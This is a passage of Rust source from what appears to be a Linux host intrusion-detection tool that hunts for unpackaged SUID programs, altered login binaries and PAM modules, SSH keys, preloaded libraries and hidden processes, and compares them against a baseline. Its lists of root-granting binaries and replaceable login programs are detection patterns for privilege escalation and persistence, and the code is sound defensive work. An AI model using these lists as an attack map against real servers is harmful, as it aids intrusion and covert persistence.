    useradd usermod userdel groupadd groupmod groupdel chpasswd vipw vigr dpkg apt apt-get apt-key snap pip update-alternatives \
    ld-linux-x86-64 ld-linux-aarch64";

/// `/usr/bin/python3.13` is Python, `/usr/bin/vim.basic` is vim, `/usr/bin/x86_64-linux-gnu-gcc-14` is gcc.
fn gives_root(path: &str) -> bool {
    let name = base(path).split('.').next().unwrap_or("");
    let tool = name.split_once("-linux-gnu").and_then(|(_, rest)| rest.split_once('-')).map_or(name, |(_, tool)| tool);
    let unnumbered = tool.trim_end_matches(|c: char| c.is_ascii_digit());
    [name, tool, unnumbered, unnumbered.trim_end_matches('-')].iter().any(|name| is_one_of(GIVES_ROOT, name))
}

/// Data of container tools and copies of whole systems: other programs than this server's, and a lot of them.
const NOT_SEARCHED: &[&str] = &[
    "/var/lib/docker",
    "/var/lib/containerd",
    "/var/lib/containers",
    "/var/lib/lxc",
    "/var/lib/lxd",
    "/var/lib/incus",
    "/var/lib/machines",
    "/var/lib/kubelet",
    "/var/lib/rancher",
    "/var/lib/snapd",
    "/var/snap",
    "/snap",
    "/nix/store",
];
/// The same in a place of the admin's choice.
const NOT_SEARCHED_PATTERNS: &[&str] =
    &["*/overlay2", "*/io.containerd.snapshotter.v1.overlayfs", "*/containers/storage/overlay", "*/.snapshots"];

/// Search the folders `$4…` for SUID and SGID files, `$2` at a time, for `$1` seconds. `$3` searches one folder and says
/// when it is done, so an unfinished one is known.
const SEARCH: &str = r#"t=$1; n=$2; one=$3; shift 3
printf '%s\0' "$@" | timeout "$t" nice -n 10 xargs -0 -n 1 -P "$n" sh -c "$one" sh"#;

/// So many of them in one folder are listed; a folder with more was not searched to the end.
const SPECIAL_AT_MOST: usize = 300;

/// Searches one folder. Every account can make files with an SGID bit, as many as it likes and with a line break in the
/// name: only programs that lend out a strong group are listed, and a line break becomes a `?`. It starts as few programs
/// as it can: there are dozens of folders, and each start takes a while where the basic tools are one big program (Ubuntu
/// 26.04).
fn search_one(strong: &[&str]) -> String {
    let skipped: Vec<String> = NOT_SEARCHED.iter().chain(NOT_SEARCHED_PATTERNS).map(|p| format!("-path '{}'", p)).collect();
    format!(
        r#"d=$1; depth=999; case $d in flat:*) d=${{d#flat:}}; depth=1 ;; esac
find "$d" -xdev -maxdepth "$depth" \( {skipped} \) -prune -o -type f -perm /111 \( -perm -4000 -uid 0 -o -perm -2000 \) \
  -printf 'suid\t%m\t%U\t%g\t%CY-%Cm-%Cd %CH:%CM\t%p\0' | tr '\n\0' '?\n' |
  folder=$1 awk -F'\t' -v strong=' {strong} ' '
    ($3 == 0 && $2 ~ /^[4567]...$/) || index(strong, " " $4 " ") {{ found = found $0 "\n"; if (++n > {most}) exit }}
    END {{ printf "%s%s\t%s\n", found, (n > {most} ? "full" : "done"), ENVIRON["folder"] }}'"#,
        skipped = skipped.join(" -o "),
        strong = strong.join(" "),
        most = SPECIAL_AT_MOST,
    )
}

/// `(files, folders that were searched to the end)`
fn parse_search(out: &str) -> (Vec<Special>, BTreeSet<String>) {
    let mut found: Vec<Special> = Vec::new();
    let mut done = BTreeSet::new();
    for line in out.lines() {
        let f: Vec<&str> = line.splitn(6, '\t').collect();
        match f[..] {
            ["done", folder] => {
                done.insert(folder.to_string());
            }
            ["suid", mode, uid, group, date, path] => found.push(Special {
                path: path.to_string(),
                mode: mode.to_string(),
                uid: uid.parse().unwrap_or(u32::MAX),
                group: group.to_string(),
                date: date.to_string(),
                ..Special::default()
            }),
            _ => {}
        }
    }
    found.retain(|s| s.suid() || STRONG_GROUPS.contains(&s.group.as_str()));
    found.sort_by(|a, b| a.path.cmp(&b.path));
    found.dedup_by(|a, b| a.path == b.path);
    (found, done)
}

/// A mounted filesystem, from `/proc/self/mountinfo`.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Mount {
    device: String,
    /// The folder of the filesystem that is mounted.
    root: String,
    point: String,
    kind: String,
    nosuid: bool,
    /// An automounter brings a folder in it (from another server) as soon as somebody looks into that one.
    indirect: bool,
}

fn parse_mounts(text: &str) -> Vec<Mount> {
    let unescape = |p: &str| p.replace("\\040", " ").replace("\\011", "\t").replace("\\012", "\n").replace("\\134", "\\");
    let mounts = text.lines().filter_map(|l| {
        let (left, right) = l.split_once(" - ")?;
        let f: Vec<&str> = left.split(' ').collect();
        let options = [f.get(5)?, right.split(' ').nth(2).unwrap_or("")].join(",");
        Some(Mount {
            device: f.get(2)?.to_string(),
            root: unescape(f.get(3)?),
            point: unescape(f.get(4)?),
            kind: right.split(' ').next()?.to_string(),
            nosuid: options.split(',').any(|o| o == "nosuid"),
            indirect: options.split(',').any(|o| o == "indirect"),
        })
    });
    mounts.collect()
}

fn below(path: &str, folder: &str) -> bool {
    path == folder || path.strip_prefix(folder.trim_end_matches('/')).is_some_and(|rest| rest.starts_with('/'))
}

/// The local filesystems where a SUID bit counts, each once: a network folder is another server's, and a second mount of
/// the same folder shows the same files.
fn searched_mounts(mounts: &[Mount]) -> Vec<&Mount> {
    const LOCAL: &[&str] = &["ext2", "ext3", "ext4", "xfs", "btrfs", "zfs", "f2fs", "jfs", "reiserfs", "bcachefs", "tmpfs"];
    let mut out: Vec<&Mount> = Vec::new();
    let mut candidates: Vec<&Mount> = mounts
        .iter()
        .filter(|m| !m.nosuid && (LOCAL.contains(&m.kind.as_str()) || m.point == "/"))
        .filter(|m| !NOT_SEARCHED.iter().any(|n| below(&m.point, n)))
        .collect();
    candidates.sort_by_key(|m| (m.root.len(), m.point.len()));
    for m in candidates {
        if !out.iter().any(|o| o.device == m.device && below(&m.root, &o.root)) {
            out.push(m);
        }
    }
    out
}

/// The folders to search, the likely ones first: the time may run out. Big folders are split, so that several can be
/// searched at once and one with a million files does not hide what the others hold. `children` lists the folders in one.
fn search_folders(mounts: &[Mount], children: &dyn Fn(&str) -> Option<Vec<String>>) -> Vec<String> {
    const SPLIT: &[&str] = &["/usr", "/var", "/home", "/opt", "/srv", "/usr/local"];
    let is_mount = |path: &str| mounts.iter().any(|m| m.point == path);
    let mut out: Vec<String> = Vec::new();
    let mut open: Vec<String> = searched_mounts(mounts).iter().map(|m| m.point.clone()).collect();
    let tops: Vec<String> = open.clone();
    while let Some(folder) = open.pop() {
        let split = tops.contains(&folder) || SPLIT.contains(&folder.as_str());
        match children(&folder).filter(|c| split && c.len() <= 100) {
            Some(list) => {
                out.push(format!("flat:{}", folder));
                let inside = list.iter().map(|name| format!("{}/{}", folder.trim_end_matches('/'), name)).filter(|p| !is_mount(p));
                open.extend(inside.filter(|p| !NOT_SEARCHED.contains(&p.as_str())));
            }
            None => out.push(folder),
        }
    }
    out.sort_by_key(|f| (!is_likely(f), f.clone()));
    out
}

/// Where a program is found by the ones who start it, or where an intruder can write. The rest is data.
fn is_likely(folder: &str) -> bool {
    let f = folder.trim_start_matches("flat:");
    folder.starts_with("flat:")
        || ["/usr", "/etc", "/root", "/tmp", "/boot", "/opt", "/bin", "/sbin", "/lib", "/var/tmp", "/var/www"].iter().any(|d| below(f, d))
}

/// The start of a copy of a whole system, when a file lies in one: `/srv/chroot/buster` of
/// `/srv/chroot/buster/usr/bin/su`.
fn system_copy(path: &str) -> Option<&str> {
    let at = ["/usr/bin/", "/usr/sbin/", "/usr/lib/", "/usr/libexec/", "/bin/", "/sbin/"].iter().filter_map(|d| path.find(d)).min()?;
    path.get(..at).filter(|p| {
        !p.is_empty() && !matches!(*p, "/usr" | "/usr/local" | "/opt") && !p.starts_with("/opt/") && !p.starts_with("/usr/local/")
    })
}

/// Programs whose replacement gives an intruder a way back in, or hides it. Checked against the package's checksum.
const LOGIN_PROGRAMS: &str = "/usr/sbin/sshd /usr/lib/openssh/sshd-session /usr/lib/openssh/sshd-auth /usr/bin/ssh /bin/login \
    /bin/ps /usr/bin/top /bin/ss /bin/netstat /usr/bin/lsof /bin/ls /usr/bin/find /usr/sbin/cron /usr/bin/dpkg";

/// The files behind those names: `/bin` is a link to `/usr/bin` on most servers, and `ls` can be a link too.
fn login_programs() -> BTreeSet<String> {
    LOGIN_PROGRAMS.split_whitespace().filter_map(|p| Path::new(p).canonicalize().ok()?.to_str().map(String::from)).collect()
}

const MODULE_FOLDERS: &[&str] = &["/usr/lib/security", "/lib/security", "/lib64/security"];

/// All login modules (PAM) on this server.
fn login_modules() -> Vec<String> {
    let mut folders: Vec<String> = MODULE_FOLDERS.iter().map(|f| f.to_string()).collect();
    for lib in ["/usr/lib", "/lib"] {
        let Ok(dir) = std::fs::read_dir(lib) else {
            continue;
        };
        // `/lib` is a link to `/usr/lib` on most servers: once is enough
        if lib == "/lib" && Path::new(lib).is_symlink() {
            continue;
        }
        folders.extend(
            dir.flatten()
                .filter_map(|e| e.file_name().into_string().ok())
                .filter(|n| n.contains("-linux-"))
                .map(|n| format!("{}/{}/security", lib, n)),
        );
    }
    let mut out: Vec<String> = Vec::new();
    for folder in folders.iter().filter(|f| Path::new(f).canonicalize().is_ok_and(|real| real == Path::new(f.as_str()))) {
        let Ok(dir) = std::fs::read_dir(folder) else {
            continue;
        };
        out.extend(
            dir.flatten()
                .filter_map(|e| e.file_name().into_string().ok())
                .filter(|n| n.ends_with(".so"))
                .map(|n| format!("{}/{}", folder, n)),
        );
    }
    out.sort();
    out
}

/// Checksums by path, and whether there was time for all of them: a disk can be slow. `tool` is `md5sum` or `sha256sum`.
fn checksums(tool: &str, paths: &[String]) -> (BTreeMap<String, String>, bool) {
    if paths.is_empty() {
        return (BTreeMap::new(), true);
    }
    parse_checksums(&read_script(&format!("printf '%s\\0' \"$@\" | xargs -0 {} --; echo @@end", tool), paths, 20).0)
}

fn parse_checksums(out: &str) -> (BTreeMap<String, String>, bool) {
    let sums = out.lines().filter_map(checksum_line).map(|(sum, path)| (path, sum)).collect();
    (sums, out.lines().last() == Some("@@end"))
}

// ---------------------------------------------------------------------------------------------------------------------
// The baseline
// ---------------------------------------------------------------------------------------------------------------------

#[derive(Debug, Default, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct Account {
    pub uid: u32,
    /// It has a login shell.
    pub login: bool,
    pub password: bool,
}

/// What was there when the baseline was recorded. No secrets: of files only checksums of their lines.
#[derive(Debug, Default, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct Snapshot {
    pub version: u32,
    /// Unix time.
    pub taken: u64,
    pub accounts: BTreeMap<String, Account>,
    /// Group → members, for the groups that give root's rights in one way or another.
    pub members: BTreeMap<String, BTreeSet<String>>,
    pub keys: Vec<Key>,
    /// Path of a key file → the checksums of its lines without a key that sq can read.
    pub odd_key_lines: BTreeMap<String, BTreeSet<String>>,
    /// Path → the checksum of each line that counts, for files that are not as a package brought them.
    pub files: BTreeMap<String, Vec<String>>,
    /// The same for the sudo, cron and login rules that packages brought: it shows later which lines somebody changed.
    pub packaged: BTreeMap<String, Vec<String>>,
    /// SUID programs and login modules that belong to no package: path → permissions and checksum.
    pub programs: BTreeMap<String, String>,
    /// SUID programs that packages brought: path → permissions and group. Of the folders in `unsearched` nothing is known.
    pub packaged_programs: BTreeMap<String, String>,
    pub unsearched: Vec<String>,
    /// Libraries of no package that are forced into programs: path → checksum.
    pub libraries: BTreeMap<String, String>,
}

impl Snapshot {
    fn day(&self) -> String {
        sys::format_date((self.taken / 86_400) as i64)
    }
}

#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub enum Baseline {
    #[default]
    None,
    /// The file is there but makes no sense.
    Damaged,
    Known(Box<Snapshot>),
}

impl Baseline {
    fn parse(text: Option<&str>) -> Self {
        let snapshot = text.map(|t| serde_json::from_str::<Snapshot>(t).ok().filter(|s| s.version > 0 && s.taken > 0));
        match snapshot {
            None => Baseline::None,
            Some(None) => Baseline::Damaged,
            Some(Some(s)) => Baseline::Known(Box::new(s)),
        }
    }

    fn known(&self) -> Option<&Snapshot> {
        match self {
            Baseline::Known(s) => Some(s),
            _ => None,
        }
    }
}

/// The lines of a file that count, with a checksum each. Comments and empty lines are left out, except the ones that sudo
/// reads as rules (`#include`, `#1000 ALL=…`).
fn line_sums(area: Area, text: &str) -> Vec<(usize, String)> {
    let is_rule = |l: &str| area == Area::Sudo && (l.starts_with("#include") || l[1..].starts_with(|c: char| c.is_ascii_digit()));
    text.lines()
        .enumerate()
        .map(|(i, l)| (i + 1, l.trim()))
        .filter(|(_, l)| !l.is_empty() && (!l.starts_with('#') || is_rule(l)))
        .map(|(n, l)| (n, short_sum(l)))
        .collect()
}

/// Lines that are new, and how many are gone.
fn changed_lines(old: &[String], new: &[(usize, String)]) -> (Vec<usize>, usize) {
    let mut left: HashMap<&str, usize> = HashMap::new();
    for sum in old {
        *left.entry(sum).or_default() += 1;
    }
    let mut added = Vec::new();
    for (n, sum) in new {
        match left.get_mut(sum.as_str()) {
            Some(count) if *count > 0 => *count -= 1,
            _ => added.push(*n),
        }
    }
    (added, left.values().sum())
}

// ---------------------------------------------------------------------------------------------------------------------
// State
// ---------------------------------------------------------------------------------------------------------------------

#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct IntrusionState {
    pub root: bool,
    pub now: u64,
    pub processes: Vec<Process>,
    pub containers: BTreeMap<String, String>,
    pub passwd: Vec<PasswdEntry>,
    /// Accounts that are not in /etc/passwd and have files here: of a directory (SSSD, LDAP) or a cloud login (Google OS
    /// Login). Their files are read like all others, but who comes and goes there is no news.
    pub directory: Vec<PasswdEntry>,
    /// Those of them that a program runs as: id → name.
    pub running: BTreeMap<u32, String>,
    /// Where an automounter brings their home folders from another server: not read, it would have to bring them all.
    pub fetched: BTreeSet<String>,
    pub groups: Vec<GroupEntry>,
    pub passwords: BTreeMap<String, PwStatus>,
    /// Path → account.
    pub key_files: BTreeMap<String, String>,
    /// Programs of git servers that keys of an account name, and that this account can't change: (account, program).
    pub git_programs: BTreeSet<(String, String)>,
    /// The keys in the files, once they have been read: they can be a lot.
    keys: Option<Keys>,
    pub files: Vec<File>,
    /// Files and folders the sudo rules include from elsewhere.
    pub more_sudo: Vec<String>,
    /// Scripts that a cron job or service starts: (the file that starts it, script, content).
    pub scripts: Vec<(String, String, String)>,
    pub special: Vec<Special>,
    /// Folders that were not searched to the end.
    pub unsearched: Vec<String>,
    /// Checksums (MD5) of the programs and modules that decide who gets in.
    pub login_programs: BTreeMap<String, String>,
    pub packages: Packages,
    /// dpkg works right now: files and checksums don't match for a moment.
    pub installing: bool,
    /// The path of the sq that runs now.
    pub own_program: String,
    pub upgrades: Vec<(i64, String)>,
    pub baseline: Baseline,
    /// Files that are longer than any of their kind has to be: not read.
    pub too_long: Vec<String>,
    /// Files of the system with a line break in their name: not read.
    pub odd_names: Vec<String>,
    /// Accounts whose files could not be read to the end.
    pub unread: BTreeSet<String>,
    /// Programs that `ps` and `ls` do not show: (id, name).
    pub hidden: Vec<(u32, String)>,
    /// What `/etc/ld.so.preload` loads as sq itself reads it (`None`: only root may), and whether other programs see that.
    pub preload: Option<String>,
    pub preload_hidden: bool,
    /// The libraries that are forced into programs, as they are named there → the file that is loaded. What is not there
    /// does nothing.
    pub libraries: BTreeMap<String, String>,
    /// Checksums (SHA-256) of those that no package brought and only root can change.
    pub library_sums: BTreeMap<String, String>,
    /// When dpkg wrote the list of the files of a package: `2026-12-24 21:10`, local time.
    pub unpacked: BTreeMap<String, String>,
    /// What could not be read.
    pub gaps: Vec<Gap>,
}

/// Something that could not be read to the end: a name for its finding, and what it is.
pub type Gap = (&'static str, &'static str);
const PROGRAMS: Gap = ("programs", "the list of running programs");
const ACCOUNTS: Gap = ("accounts", "the accounts of this server");
const FILES: Gap = ("files", "the files that start something or give rights");
const SCRIPTS: Gap = ("scripts", "the scripts that jobs start");
const PACKAGES: Gap = ("packages", "which files belong to a package (/var/lib/dpkg/info)");
const SUMS: Gap = ("sums", "the checksums of programs, services and login modules");

/// So many keys of one account are read. Nobody has more by hand, and each one takes memory.
const KEYS_AT_MOST: usize = 5_000;

/// The keys that let somebody in.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
struct Keys {
    list: Vec<Key>,
    /// Those a cloud provider added for a few minutes. They are never recorded as normal.
    short_lived: Vec<Key>,
    /// How many more a git server keeps for its users.
    of_git: usize,
    /// Path of a key file → the number and the checksum of its lines without a key that sq can read. sshd passes over such
    /// a line as well, unless it is newer than sq and knows one more type.
    odd: BTreeMap<String, Vec<(usize, String)>>,
    /// The accounts that have more of them.
    too_many: BTreeSet<String>,
}

impl IntrusionState {
    /// All accounts, wherever they come from.
    fn people(&self) -> impl Iterator<Item = &PasswdEntry> {
        self.passwd.iter().chain(&self.directory)
    }

    fn user(&self, uid: Option<u32>) -> String {
        let name = |uid: u32| {
            let known = self.people().find(|p| p.uid == uid).map(|p| &p.name).or(self.running.get(&uid));
            known.cloned().unwrap_or_else(|| format!("uid {}", uid))
        };
        uid.map(name).unwrap_or("an unknown account".to_string())
    }

    fn container(&self, p: &Process) -> String {
        container_id(&p.cgroup).map(|id| self.containers.get(id).cloned().unwrap_or(id.chars().take(12).collect())).unwrap_or_default()
    }

    /// `as www-data`, `in the container web`
    fn whose(&self, p: &Process) -> String {
        match p.owner() {
            Owner::Container => format!("in the container {}", self.container(p)),
            Owner::Guest => "in an LXC container or a virtual machine".to_string(),
            _ => format!("as {}", self.user(p.uid)),
        }
    }

    fn area(&self, f: &File) -> Option<Area> {
        if self.key_files.contains_key(&f.path) { None } else { Area::of(&f.path, &self.more_sudo) }
    }

    /// The files that are in use and that no package brought as they are, with what they are for.
    fn own_files(&self) -> Vec<(&File, Area)> {
        let own = self.files.iter().filter_map(|f| {
            let area = self.area(f).filter(|a| is_used(&f.path, *a))?;
            if self.packages.brought(&f.path, &f.md5) || is_from_sq(f, &self.own_program) || is_from_snapd(f) {
                return None;
            }
            // the package copies it there, so it belongs to none
            if f.path == SSHD_CONFIG && self.packages.is_original(SSHD_CONFIG_SHIPPED, &f.md5) == Some(true) {
                return None;
            }
            // `systemctl enable` makes links: what counts is the file they point to, once
            if let Some(target) = &f.link {
                let is_target = |path: &str| short_path(path) == short_path(target);
                let twice = |other: &File| is_target(&other.path) || (other.link.as_deref().is_some_and(is_target) && other.path < f.path);
                if self.packages.brought(target, &f.md5) || self.files.iter().any(twice) {
                    return None;
                }
            }
            Some((f, area))
        });
        own.collect()
    }

    /// The SUID programs and login modules that no package brought.
    fn own_programs(&self) -> impl Iterator<Item = &Special> {
        self.special.iter().filter(|s| self.packages.owner(&s.path).is_none())
    }

    fn keys(&self) -> Cow<'_, Keys> {
        self.keys.as_ref().map_or_else(|| Cow::Owned(self.read_keys()), Cow::Borrowed)
    }

    /// Every key once. A git server works with an account of its own: a key that opens root is never one of its users'.
    fn read_keys(&self) -> Keys {
        let mut out = Keys::default();
        let mut seen: BTreeSet<(&str, String, String)> = BTreeSet::new();
        let mut counts: BTreeMap<&str, usize> = BTreeMap::new();
        for f in &self.files {
            let Some(account) = self.key_files.get(&f.path) else {
                continue;
            };
            let of_root = self.uid_of(account) == Some(0);
            let count = counts.entry(account).or_default();
            for (at, line) in f.content.lines().enumerate() {
                let Some(parts) = ssh_keys::parts(line) else {
                    continue;
                };
                // only counted: a git server has thousands of them
                let of_git = |program: String| self.git_programs.contains(&(account.clone(), program));
                if !of_root && parts.key.is_some() && git_program(parts.options).is_some_and(of_git) {
                    out.of_git += 1;
                    continue;
                }
                *count += 1;
                if *count > KEYS_AT_MOST {
                    out.too_many.insert(account.clone());
                    break;
                }
                let Some(key) = parse_key(&parts) else {
                    out.odd.entry(f.path.clone()).or_default().push((at + 1, short_sum(line.trim())));
                    continue;
                };
                if seen.insert((account, key.fingerprint.clone(), key.options.clone())) {
                    let list = if key.is_short_lived(self.now as i64) { &mut out.short_lived } else { &mut out.list };
                    list.push(Key { account: account.clone(), path: f.path.clone(), ..key });
                }
            }
        }
        out
    }

    /// The account that can write this file; `None`: only root.
    fn account_of<'a>(&'a self, path: &'a str) -> Option<&'a str> {
        if let Some(name) = path.strip_prefix(CRONTABS) {
            return Some(name).filter(|name| self.uid_of(name) != Some(0));
        }
        if path.starts_with(AT_JOBS) {
            return Some(AT);
        }
        let not_root = |name: &&str| self.uid_of(name) != Some(0);
        if let Some(account) = self.key_files.get(path) {
            return Some(account.as_str()).filter(not_root);
        }
        let homes = self.people().filter(|p| p.home.len() > 1 && below(path, &p.home));
        // the innermost folder; root's name counts when two accounts share one
        homes.max_by_key(|p| (p.home.trim_end_matches('/').len(), p.uid == 0)).map(|p| p.name.as_str()).filter(not_root)
    }

    /// `lena, git and 3 more`
    fn names_of_unread(&self) -> String {
        some_of(&self.unread.iter().map(|a| printable(a, 40)).collect::<Vec<_>>(), 6)
    }

    /// Nothing is missing in what was read.
    fn is_whole(&self) -> bool {
        self.gaps.is_empty() && self.unread.is_empty() && self.too_long.is_empty() && self.odd_names.is_empty()
    }

    /// It could not be read, so nothing is known about it: neither new nor gone.
    fn is_unread(&self, path: &str) -> bool {
        self.account_of(path).is_some_and(|account| self.unread.contains(account))
            || self.too_long.iter().any(|p| p == path)
            || (self.gaps.contains(&FILES) && self.account_of(path).is_none())
    }

    /// What is suspicious in this file.
    fn signs_of(&self, f: &File, area: Area) -> Vec<Sign> {
        signs(&f.path, area, &f.content, &|library| !self.libraries.contains_key(library) || self.library_from(library).is_some())
    }

    /// Who brought a library that is forced into programs: a package, or an agent that is known. `None`: nobody known.
    fn library_from(&self, name: &str) -> Option<String> {
        let file = self.libraries.get(name).map_or(name, String::as_str);
        let agent = KNOWN_LIBRARIES.iter().find(|(part, _)| file.contains(part)).map(|(_, name)| name.to_string());
        let by = self.packages.owner(file).map(|p| format!("package {}", p)).or(agent);
        by.filter(|_| !is_odd_place(file) && !in_temp(file) && !is_hidden(file))
    }

    fn date(&self, path: &str) -> &str {
        self.files.iter().find(|f| f.path == path).map_or("", |f| f.date.as_str())
    }

    /// The packages dpkg worked on within two minutes of this moment.
    fn installed_at(&self, date: &str) -> Vec<String> {
        let Some(when) = sys::parse_iso_epoch(&format!("{}:30", date)) else {
            return Vec::new();
        };
        let near: BTreeSet<&String> = self.upgrades.iter().filter(|(t, _)| (t - when).abs() <= 2 * MINUTE).map(|(_, p)| p).collect();
        near.into_iter().cloned().collect()
    }

    /// The programs of packages that got a SUID or SGID bit since the baseline.
    fn new_rights(&self) -> Vec<&Special> {
        let Some(old) = self.baseline.known().filter(|old| !old.packaged_programs.is_empty()) else {
            return Vec::new();
        };
        let before: HashMap<&str, &str> = old.packaged_programs.iter().map(|(path, rights)| (short_path(path), rights.as_str())).collect();
        let is_new = |p: &&Special| {
            let seen_then = !old.unsearched.iter().any(|folder| below(&p.path, folder));
            !p.mode.is_empty()
                && self.packages.owner(&p.path).is_some()
                && seen_then
                && before.get(short_path(&p.path)).is_none_or(|rights| p.gives_more_than(rights))
        };
        self.special.iter().filter(is_new).collect()
    }

    /// As it was when the baseline was recorded, as far as that can be told: there may have been no time for its checksum.
    fn is_recorded(&self, p: &Special) -> bool {
        let before = self.baseline.known().and_then(|old| old.programs.get(&p.path));
        let untold = p.sha256.is_empty() && self.gaps.contains(&SUMS);
        before.is_some_and(|before| *before == p.record() || (untold && before.starts_with(&p.record())))
    }

    /// Did this program change when dpkg worked on its package? The list of its files is written when it is unpacked; what
    /// the package sets up by itself comes a little later.
    fn came_with_package(&self, p: &Special) -> bool {
        let when = |date: &str| sys::parse_iso_epoch(&format!("{}:30", date));
        let unpacked = self.packages.owner(&p.path).and_then(|package| when(self.unpacked.get(package)?));
        let together = when(&p.date).zip(unpacked).is_some_and(|(changed, unpacked)| (-2 * MINUTE..=HOUR).contains(&(changed - unpacked)));
        together || !self.installed_at(&p.date).is_empty()
    }

    /// Do these lines of a PAM file only name login modules of packages, without anything odd?
    fn names_only_packaged_modules(&self, file: &File, lines: &[usize]) -> bool {
        let from_package = |module: &str| self.packages.files.keys().any(|path| path.contains("/security/") && base(path) == module);
        let is_plain = |line: &str| {
            let rule = commands::parse_rule(line).filter(|_| !line.ends_with('\\'));
            rule.is_some_and(|rule| rule.module != "pam_exec.so" && from_package(&rule.module))
        };
        let all: Vec<&str> = file.content.lines().collect();
        lines.iter().all(|n| all.get(n - 1).is_some_and(|line| is_plain(line.trim()))) && self.signs_of(file, Area::Pam).is_empty()
    }

    /// The checksum of a library that is forced into programs, by the name it has there.
    fn library_sum(&self, name: &str) -> Option<(&String, &String)> {
        self.library_sums.get_key_value(self.libraries.get(name)?)
    }

    fn uid_of(&self, account: &str) -> Option<u32> {
        self.people().find(|p| p.name == account).map(|p| p.uid)
    }

    /// Everything the baseline keeps, as it is now.
    pub fn snapshot(&self) -> Snapshot {
        let password = |name: &str| matches!(self.passwords.get(name), Some(PwStatus::Usable | PwStatus::Empty));
        let accounts =
            self.passwd.iter().map(|p| (p.name.clone(), Account { uid: p.uid, login: p.has_login_shell(), password: password(&p.name) }));
        let wanted =
            strong_groups(&self.files.iter().filter(|f| self.area(f) == Some(Area::Sudo)).map(|f| f.content.as_str()).collect::<Vec<_>>());
        let members = self
            .groups
            .iter()
            .filter(|g| wanted.contains(&g.name) || wanted.contains(&format!("#{}", g.gid)))
            .map(|g| (g.name.clone(), g.all_members(&self.passwd).into_iter().collect()));
        let sums = |f: &File, area| line_sums(area, &f.content).into_iter().map(|(_, sum)| sum).collect::<Vec<_>>();
        let files = self
            .own_files()
            .into_iter()
            .filter(|(f, area)| area.is_kept() || self.signs_of(f, *area).iter().any(|s| s.level == Level::Warn));
        let packaged = self.files.iter().filter(|f| self.packages.brought(&f.path, &f.md5)).filter_map(|f| {
            let area = self.area(f).filter(|a| matches!(a, Area::Sudo | Area::Cron | Area::Pam) && is_used(&f.path, *a))?;
            Some((f.path.clone(), sums(f, area)))
        });
        let odd_key_lines = |odd: &BTreeMap<String, Vec<(usize, String)>>| {
            odd.iter().map(|(path, lines)| (path.clone(), lines.iter().map(|(_, sum)| sum.clone()).collect())).collect()
        };
        Snapshot {
            version: BASELINE_VERSION,
            taken: self.now,
            accounts: accounts.collect(),
            members: members.collect(),
            keys: self.keys().list.clone(),
            odd_key_lines: odd_key_lines(&self.keys().odd),
            files: files.map(|(f, area)| (f.path.clone(), sums(f, area))).collect(),
            packaged: packaged.collect(),
            programs: self.own_programs().map(|s| (s.path.clone(), s.record())).collect(),
            packaged_programs: self
                .special
                .iter()
                .filter(|s| !s.mode.is_empty() && self.packages.owner(&s.path).is_some())
                .map(|s| (s.path.clone(), s.rights()))
                .collect(),
            unsearched: self.unsearched.clone(),
            libraries: self.library_sums.clone(),
        }
    }
}

/// The groups that give root's rights in one way or another: the usual ones, and those named in the sudo rules.
fn strong_groups(sudoers: &[&str]) -> BTreeSet<String> {
    let usual = users::SUDO_GROUPS.iter().chain(users::ROOT_GROUPS.iter().map(|(name, _)| name)).chain(&["root", "docker"]);
    let named = sudoers.iter().flat_map(|text| text.lines()).filter_map(|l| l.trim().strip_prefix('%'));
    let named = named.map(|l| l.split([' ', '\t', '=', ',']).next().unwrap_or("").to_string()).filter(|n| !n.is_empty());
    usual.map(|g| g.to_string()).chain(named).collect()
}

/// The timer of `sq linux watch` and its service: that exact command, and only the settings sq writes there. A name or a
/// first line proves nothing, anybody can write those. The program is where sq belongs, or the one that runs now (`own`).
fn is_from_sq(f: &File, own: &str) -> bool {
    const SETTINGS: &[&str] = &[
        "Description",
        "After",
        "Wants",
        "Type",
        "Nice",
        "IOSchedulingClass",
        "MemoryMax",
        "OOMScoreAdjust",
        "TimeoutStartSec",
        "OnBootSec",
        "OnUnitActiveSec",
        "AccuracySec",
        "WantedBy",
    ];
    let known = |line: &str| match line.trim().split_once('=') {
        _ if line.trim().is_empty() || line.starts_with(['#', ';', '[']) => true,
        Some(("ExecStart", command)) => {
            let program = command.strip_suffix(" linux watch run").unwrap_or_default();
            SQ_PATHS.contains(&program) || (program.starts_with('/') && program == own)
        }
        Some((setting, _)) => SETTINGS.contains(&setting),
        None => false,
    };
    [watch::SERVICE, watch::TIMER].contains(&f.path.as_str()) && f.link.is_none() && f.content.lines().all(known)
}

const SQ_PATHS: &[&str] = &["/usr/local/bin/sq", "/usr/bin/sq"];

/// The sq that runs now, with all links followed. While it works, `sq update` can put another one in its place.
fn own_program() -> String {
    let path = std::env::current_exe().map(|p| p.canonicalize().unwrap_or(p));
    path.map(|p| p.to_string_lossy().trim_end_matches(" (deleted)").to_string()).unwrap_or_default()
}

/// snapd writes a unit for each snap and each of its versions, and rewrites them with every update.
fn is_from_snapd(f: &File) -> bool {
    if !base(&f.path).starts_with("snap") || Area::of(&f.path, &[]) != Some(Area::Unit) {
        return false;
    }
    let settings = unit_settings(&f.content);
    let value = |key: &str| settings.iter().filter(|(_, name, _)| name == key).map(|(.., value)| value.as_str()).collect::<Vec<_>>();
    let runs: Vec<(usize, String)> = unit_commands(&f.content);
    let images = value("What");
    // what a unit starts counts, whatever else is in it
    let mounts = runs.is_empty()
        && !images.is_empty()
        && images.iter().all(|w| w.starts_with("/var/lib/snapd/snaps/"))
        && value("Where").iter().all(|w| w.contains("/snap/"));
    // ` ; ` starts one more command
    let of_snap = |c: &str| (c.starts_with("/usr/bin/snap run ") || c.starts_with("/usr/bin/snap auto-import")) && !c.contains(';');
    let starts = !runs.is_empty() && runs.iter().all(|(_, c)| of_snap(c));
    let only_lists = runs.is_empty() && images.is_empty() && value("X-Snappy") == ["yes"];
    mounts || starts || only_lists
}

/// Unit files in the system's own folders, where only packages put theirs. Everybody can read the names.
fn system_units() -> Vec<String> {
    let entries = |folder: &str| {
        let dir = std::fs::read_dir(folder).into_iter().flatten().flatten();
        let list = dir.filter_map(|e| Some((format!("{}/{}", folder, e.file_name().to_str()?), e.file_type().ok()?.is_dir())));
        list.collect::<Vec<_>>()
    };
    let mut out = Vec::new();
